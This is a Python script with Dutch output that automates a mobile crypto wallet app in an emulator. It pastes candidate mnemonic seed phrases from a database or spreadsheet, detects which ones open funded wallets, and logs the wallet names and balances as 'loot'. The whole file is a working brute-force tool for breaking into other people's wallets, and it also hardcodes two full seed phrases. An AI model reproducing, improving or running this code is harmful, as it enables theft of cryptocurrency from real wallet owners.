import json
import logging
import sys
import time
import configparser
import pyautogui
import functools
import threading
import winsound

import pyperclip as pc

from Inc import Database
from Inc import Excel
from Inc import Mouse
from Inc import Graphics
from Inc import SetupWizard
from Inc import GenDB
from Inc import Log

class Bot:

    data = None
    db = None
    xl = None
    m = None
    g = None
    l = None
    verbose = None
    log = None
    corList = [[1296, 787], [2525, 738], [1605, 1052]]
    startList = [[2031, 1475], [1316, 642], [2534, 509], [1653, 1410], [1218, 613]]
    appList = [2394, 605]
    closeList = [1790, 1159]
    HomeList = [1790, 1159]
    pincodeList = [[1601, 1154], [1534, 969], [1605, 957], [1693, 957], [1524, 1017], [1626, 1010], [1686, 1016], [1530, 1080], [1629, 1085], [1699, 1077]]
    cashList = [2031, 1475]
    pasteList = [1296, 787]
    okList = [1605, 1052]
    freshList = [[1535, 1416], [702, 1343], [1637, 1444]]
    notsoFreshList = [[1263, 642], [1192, 772], [1453, 1055], [1601, 837], [1904, 483], [1977, 768]]
    window_portrait = [1429, 125, 2407, 1783]
    window_region = [630, 376, 2646, 1530]
    error_region = [653, 904, 1587, 989]
    check_coins = [1510, 517, 1717, 579]
    check_wallet_name = [1517, 585, 1718, 633]
    sentence = ""
    running = True
    length24 = False
    exiting = False
    dataType = ""
    saveFile = ""
    walletname = ""
    walletamount = ""
    walletfile = ""
    res = ""
    pin = ""
    defaultWallet = "blame timber lock trip wrist decide erode door nest market barrel unique"
    defaultWallet2 = "must sweet sell guess bacon phrase nuclear grunt desert midnight arena above"
    i = 1
    t1 = 0.2
    t2 = 1.5
    okError = 1104.6
    portraitMode = 0
    it = 55000
    t = 0

    def __init__(self, dataType, host,
                 user, password, database, port, saveFile, collum, t1, t2, filename, res, walletfile,
                 limit, resumenumber, pin, it1, it2, configfile, ft, newphone, secure, gendb, direct,
                 countdown, length24, verbose):
        self.dataType = dataType
        self.saveFile = saveFile
        self.res = res
        self.secure = secure
        self.t1 = t1
        self.t2 = t2
        self.m = Mouse.Mouse()
        self.newphone = newphone
        print(self.length24)
        self.length24 = length24
        self.pin = list(pin)
        self.verbose = verbose

        if ft:
            self.setup = SetupWizard.SetupWizard(configfile, newphone)
        if gendb:
            thread = threading.Thread(target=GenDB.GenDB, args=(host, user, password, database, port, filename, not self.newphone, self.length24))
            thread.daemon = True
            thread.start()
            time.sleep(self.t2)
        if it1:
            self.it1 = it1
        if it2:
            self.it2 = it2
        if limit:
            self.l = limit
        if resumenumber:
            self.i = resumenumber
        if self.res:
            self.resume()
        if configfile:
            self.config = configparser.ConfigParser()
            self.read_config(configfile)
        else:
            print()
            #self.log.log("Configfile Error", logging.ERROR, "Couldn't find config file -cf")
        if self.secure:
            del(self.corList[1])
        self.g = Graphics.Graphics(self.window_region, self.error_region, self.check_coins, self.check_wallet_name)
        if self.dataType == "mysql":
            self.db = Database.Database(host, user, password, database, port)
            if countdown:
                self.countdown()
            if newphone:
                self.g.testSchreenshot('img/bluestacks_error.png', self.g.window_region)
            if not direct:
                self.startApp()

            self.log = Log.Log(verbose, self.db)
            self.db.get_data_count()
            self.g.checkImage()
            self.mainMysql()
        elif self.dataType == 'excel':
            self.walletfile = walletfile
            if not self.walletfile:
                #self.log.log("Wallet file error:", logging.ERROR, "No walletfile provided -wf")
                sys.exit()
            self.xl = Excel.Excel(filename, collum)
            self.xl.loadXL()
            if countdown:
                self.countdown()
            if newphone:
                self.g.testSchreenshot('img/bluestacks_error.png', self.g.window_region)
            if not direct:
                self.startApp()
            self.g = Graphics.Graphics(self.window_region, self.error_region, self.check_coins,  self.check_wallet_name)
            self.g.checkImage()
            self.mainXL()
        else:
            print("Geen geldig data type")

    def mainLoop(self, i=False , d=False):
        for cor in self.corList:
            if self.exiting:
                sys.exit()
            if self.l:
                if self.i >= self.l:
                    sys.exit()
            if self.running:
                if not self.g.checkCrashed(self.it1, self.it2) or not self.g.checkBlack() or self.g.checkState() or not self.g.checkPin(self.it1):
                    if not self.length24:
                        self.sentence = str(self.db.get_data_row(self.i)).strip("(',)")
                    else:
                        self.sentence = str(self.db.get_data_row_24(self.i)).strip("(',)")
                    self.m.x = cor[0]
                    self.m.y = cor[1]
                    if not self.secure:
                        if functools.reduce(lambda x, y: x and y, map(lambda p, q: p == q, cor, self.pasteList), True):
                            if(not i and not d):
                                pc.copy(
                                    str(self.sentence))
                            else:
                                self.sentence = str(d).strip("[]'")
                                pc.copy(self.sentence)
                    if functools.reduce(lambda x, y: x and y, map(lambda p, q: p == q, cor, self.okList), True):
                        if not self.l and not i and not d:
                            print("Checking passphrase {0} out of {1}".format(self.i, self.db.count[0]))
                        elif not self.l and i and d:
                            print("Checking passphrase {0} out of {1}".format(i, len(self.xl.data)))
                        elif self.l and not i and not d:
                            print("Checking passphrase {0} out of {1}".format(self.i, self.l))
                        else:
                            print("Checking passphrase {0} out of {1}".format(i, len(self.xl.data)))
                        self.i += 1
                        print("Error:" in self.g.checkError())
                        print("Invalid mnemonic phrase" in self.g.checkError())
                        if "Error:" in self.g.checkError() or "Invalid mnemonic phrase" in self.g.checkError():
                            self.m.y = self.okError
                        if not "Error importing keystore" in self.g.checkError():
                            if self.g.compareImage(self.it1):
                                time.sleep(self.t2)
                                self.resetWallet()
                                self.g.checkImage()
                                break
                    self.m.mouseAction(self.t1)
                    print("ja X: %s Y: %s"%(cor[0], cor[1]))

                    if self.secure:
                        if functools.reduce(lambda x, y: x and y,
                                            map(lambda p, q: p == q, cor, self.corList[0]),
                                            True):
                            if not i and not d:
                                pyautogui.hotkey('ctrl', 'a')
                                pc.copy(self.sentence)
                                pyautogui.hotkey('ctrl', 'v')
                            else:
                                pyautogui.hotkey('ctrl', 'a')
                                pc.copy(str(d).strip("[]'"))
                                pyautogui.hotkey('ctrl', 'v')
                    self.save_data()
                else:
                    self.resetApp()

    def resetApp(self):
        time.sleep(self.t2)
        self.closeApp()
        time.sleep(self.t2)
        self.startApp()

    def mainMysql(self):
        if self.newphone:
            self.g.testSchreenshot('img/chrashed.png', self.window_region)
        while self.i <= int(self.db.count[0]):
            self.mainLoop()


    def mainXL(self):
        for i, d in enumerate(self.xl.data[self.i:]):
            self.mainLoop(i, d)

    def read_config(self, file):
        if self.config.read(file):
            self.config.read(file)
            for section in self.config.sections():
                if section == 'cord':
                    for k, v in self.config.items(section):
                        v = json.loads(v)
                        if k == 'mainlist':
                            self.corList = v
                        elif k == 'resetlist':
                            self.resetList = v
                        elif k == 'startlist':
                            self.startList = v
                        elif k == 'applist':
                            self.appList = v
                        elif k == 'pincodelist':
                            self.pincodeList = v
                        elif k == 'cashlist':
                            self.cashList = v
                        elif k == 'oklist':
                            self.okList = v
                        elif k == 'pastelist':
                            self.pasteList = v
                        elif k == 'freshlist':
                            self.freshList = v
                        elif k == 'notsofreshlist':
                            self.notsoFreshList = v
                        elif k == 'okerror':
                            self.okError = v
                        elif k == 'portraitmode':
                            self.portraitMode = v
                        elif k == 'closelist':
                            self.closeList = v
                        elif k == 'homelist':
                            self.HomeList = v
                        else:
                            print("Config corupted key {0}".format(k))
                elif section == 'region':
                    for k, v in self.config.items(section):
                        v = json.loads(v)
                        if k == 'window_region':
                            self.window_region = v
                        elif k == 'window_portrait':
                            self.window_portrait = v
                        elif k == 'error_region':
                            self.error_region = v
                        elif k == 'check_coins':
                            self.check_coins = v
                        elif k == 'check_wallet_name':
                            self.check_wallet_name = v
                        else:
                            print("Corupted config file !")
        else:
            return False

    def save_data(self):
        with open(self.saveFile, 'w') as f:
            f.write(str(self.i))
        f.close()

    def resume(self):
        with open(self.res, 'r') as f:
            self.i = int(f.read())
        f.close()

    def savewallet(self):
        with open(self.walletfile, 'w') as f:
            f.write(self.walletname)
        f.close()

    def printWalletInfo(self):
        self.db.get_data_count()
        walletInfo = list(self.db.get_wallet_info())
        if walletInfo:
            print("Van alle %d zinnen zijn er %d goed"%(self.db.count[0], len(walletInfo)))
            for w in walletInfo:
                print('De volgende wallet is gevallen\nID: %d\nNaam: %s\nHoeveelheid geld: %d\nwoordenID: %d\nl_woordenID: %d\nzinnenID: %d'%(w[0], w[1], w[2], w[3], 0, w[4]))

    def resetWallet(self):
        print("Hij heeft een wallet gevonden")
        print(self.sentence)
        time.sleep(self.t2+5)
        if self.pin and self.g.checkPin(self.it1):
            self.enterPin()
        for cor in self.startList:
            if self.exiting:
                break
            if self.running:
                print(self.sentence)
                print("Checkbalck = %s, CheckPin = %s, checkstate = %s"%(self.g.checkBlack(), self.g.checkPin(self.it1), self.g.checkState()))
                if not self.g.checkBlack() and not self.g.checkPin(self.it1) and self.g.checkState():
                    print(self.sentence)
                    if functools.reduce(lambda x, y: x and y, map(lambda p, q: p == q, cor, self.startList[0]), True):
                        if self.g.checkCoins() != 0:
                            print("Hij heeft buit !")
                            winsound.Beep(1200, 500)
                        print("Er zit helaas niks in, volgende keer beter dan maar he !")
                        pyautogui.scroll(50)
                        self.walletname = self.g.checkwalletName()
                        self.walletamount = self.g.checkCoins()
                        if self.dataType == "mysql":
                            print(self.length24)
                            if not self.length24:
                                print(self.sentence)
                                print("Condition is %r"%(self.db.get_word_id(self.sentence) and self.db.get_sent_id(self.sentence)))
                                if self.db.get_word_id(self.sentence) and self.db.get_sent_id(self.sentence):
                                    woordenID = ' '.join(map(str, self.db.get_word_id(self.sentence))).strip('(,)')
                                    zinnenID = ' '.join(map(str, self.db.get_sent_id(self.sentence)))
                                    print(woordenID, zinnenID)
                                    self.db.save_wallet(self.walletname, self.walletamount, woordenID, zinnenID)
                                    print("wallet toegevoegd aan de lijst")
                                    self.printWalletInfo()
                                else:
                                    print("Sorry maar %s staat niet in de database"%(self.sentence))
                            else:
                                if self.db.get_word_id_24(self.sentence) and self.db.get_sent_id_24(self.sentence):
                                    woordenID = ' '.join(map(str, self.db.get_word_id_24(self.sentence))).strip('(,)')
                                    zinnenID = ' '.join(map(str, self.db.get_sent_id_24(self.sentence)))
                                    print(woordenID, zinnenID)
                                    self.db.save_wallet(self.walletname, self.walletamount, woordenID, zinnenID)
                                    print("wallet toegevoegd aan de lijst")
                                    self.printWalletInfo()
                        else:
                            self.savewallet()
                    self.m.x = cor[0]
                    self.m.y = cor[1]
                    self.m.mouseAction(self.t1)
                    print("ja X: %s Y: %s" % (cor[0], cor[1]))
                    self.g.checkImage()
                    time.sleep(self.t2)
                else:
                    self.resetApp()

    def countdown(self):
        for i in range(10, 0, -1):
            time.sleep(1)
            print("Programm starting in {0} seconds open the window now".format(i))

    def closeApp(self):
        time.sleep(self.t2)
        print("CLosing app")
        i = 0
        for cor in self.closeList:
            if self.exiting:
                sys.exit()
            if self.running:
                if self.g.checkPin(self.it1):
                    self.m.x = self.portraitMode[i]
                else:
                    self.m.x = cor[0]
                self.m.y = cor[1]
                self.m.mouseAction(self.t1)
        i += 1
        time.sleep(self.t2+3)

    def startApp(self):
        print("starting app")
        time.sleep(self.t2)
        if self.g.checkBluestacks(self.it1):
            self.m.x = self.appList[0][0]
            self.m.y = self.appList[0][1]
            self.m.mouseAction(self.t1)
        self.m.x = self.appList[1][0]
        self.m.y = self.appList[1][1]
        self.m.mouseAction(self.t2)
        if not self.newphone:
            self.g.testSchreenshot('pin.png', self.window_region)
            if self.g.checkPin(self.it1):
                self.enterPin()
            else:
                self.m.x = self.appList[1][0]
                self.m.y = self.appList[1][1]
                self.m.mouseAction(self.t1)

        time.sleep(self.t2)
        if self.newphone:
            self.initPhone()
        else:
            time.sleep(self.t2+3)
        if self.g.checkPin(self.it1):
            self.enterPin()
        if self.g.checkPin(self.it1):
            self.enterPin()
        for cor in self.startList:
            time.sleep(self.t2)
            if self.exiting:
                sys.exit()
            if self.running:
                print( self.g.checkCrashed((self.it1 + 1200), self.it2))
                print(not self.g.checkBlack())
                print( self.g.checkState())
                if self.g.checkCrashed((self.it1 + 1200), self.it2) and not self.g.checkBlack() and self.g.checkState():
                    print("X: %s Y: %s"%(cor[0], cor[1]))
                    self.m.x = cor[0]
                    self.m.y = cor[1]
                    self.m.mouseAction(self.t1)
                    if functools.reduce(lambda x, y: x and y, map(lambda p, q: p == q, cor, self.startList[1]),
                                        True):
                        time.sleep(self.t2)
                else:
                    self.resetApp()


    def enterPin(self):
        for p in self.pin:
            if self.exiting:
                sys.exit()
            if self.running:
                if self.g.checkState():
                    i = int(p)
                    self.m.x = self.pincodeList[i][0]
                    self.m.y = self.pincodeList[i][1]
                    self.m.mouseAction(self.t1)

    def initPhone(self):
        print("De telefoon nu opnieuw instellen")
        for cor in self.freshList:
            if self.exiting:
                sys.exit()
            if self.running:
                self.m.x = cor[0]
                self.m.y = cor[1]
                time.sleep(self.t2)
                self.m.mouseAction(self.t1)
        time.sleep(self.t2+3)
        self.g.testSchreenshot('img/pin.png', self.window_region)
        if self.pin and self.g.checkPin(self.it1):
            self.enterPin()
        time.sleep(self.t2)
        if self.pin and self.g.checkPin(self.it1):
            self.enterPin()
        time.sleep(self.t2)
        for i, cor in enumerate(self.notsoFreshList):
            if self.exiting:
                sys.exit()
            if self.running:
                self.m.x = cor[0]
                self.m.y = cor[1]
                self.m.mouseAction(self.t1)
                time.sleep(self.t2+3)
                if functools.reduce(lambda x, y: x and y, map(lambda p, q: p == q, cor, self.notsoFreshList[0]),
                                    True):
                    self.m.mouseAction(self.t1)
                    time.sleep(self.t2)
                    pc.copy(self.defaultWallet.strip(',()'))
                    pyautogui.hotkey('ctrl', 'a')
                    time.sleep(self.t2+4)
                    pyautogui.hotkey('ctrl', 'v')
                    self.g.testSchreenshot('img/crashed.png', self.window_region)
                elif functools.reduce(lambda x, y: x and y, map(lambda p, q: p == q, cor, self.notsoFreshList[2]),
                                    True):

                    for homecor in self.HomeList:
                        self.m.x = homecor[0]
                        self.m.y = homecor[1]
                        time.sleep(self.t2+3)
                        self.m.mouseAction(self.t1)
                    if self.pin and self.g.checkPin(self.it1):
                        self.enterPin()
                    time.sleep(self.t2+5)
                elif functools.reduce(lambda x, y: x and y, map(lambda p, q: p == q, cor, self.notsoFreshList[3]),
                                      True):
                    self.m.mouseAction(self.t1)
                    self.g.testSchreenshot('img/crashed2.png', self.window_region)
                    time.sleep(self.t2+7)
                    return False



